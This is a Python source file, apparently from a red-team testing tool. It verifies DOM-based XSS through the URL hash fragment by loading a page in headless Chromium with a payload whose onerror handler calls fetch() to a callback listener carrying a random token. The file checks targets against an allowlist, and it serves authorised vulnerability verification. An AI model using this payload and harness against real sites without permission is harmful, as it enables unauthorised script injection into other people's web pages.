import secrets

from playwright.sync_api import sync_playwright

from redteam.transport.allowlist import check_allowed
from redteam.verify.callback_listener import CallbackListener


def verify_dom_based_xss_via_hash(base_url: str, timeout_ms: int = 5000) -> dict:
    """
    Confirms DOM-based XSS specifically via the URL hash fragment
    (location.hash), which the browser never sends to the server at all —
    proving the injection happens entirely client-side in the page's own
    JavaScript. Confirmed only if the callback token actually reaches our
    listener, never on the page merely loading without error.
    """
    check_allowed(base_url)

    token = secrets.token_hex(8)
    listener = CallbackListener()
    listener.start()

    payload = f"<img src=x onerror=\"fetch('{listener.callback_url}/{token}')\">"
    url = f"{base_url}/#/search?q={payload}"

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(
                executable_path="/usr/bin/chromium", args=["--no-sandbox"]
            )
            page = browser.new_page()
            check_allowed(url)
            page.goto(url, timeout=timeout_ms)
            page.wait_for_timeout(1500)
            browser.close()
    finally:
        confirmed = listener.received(token)
        listener.stop()

    return {
        "confirmed": confirmed,
        "token": token,
        "payload": payload,
        "vector": "location.hash (client-side only, never sent to server)",
    }
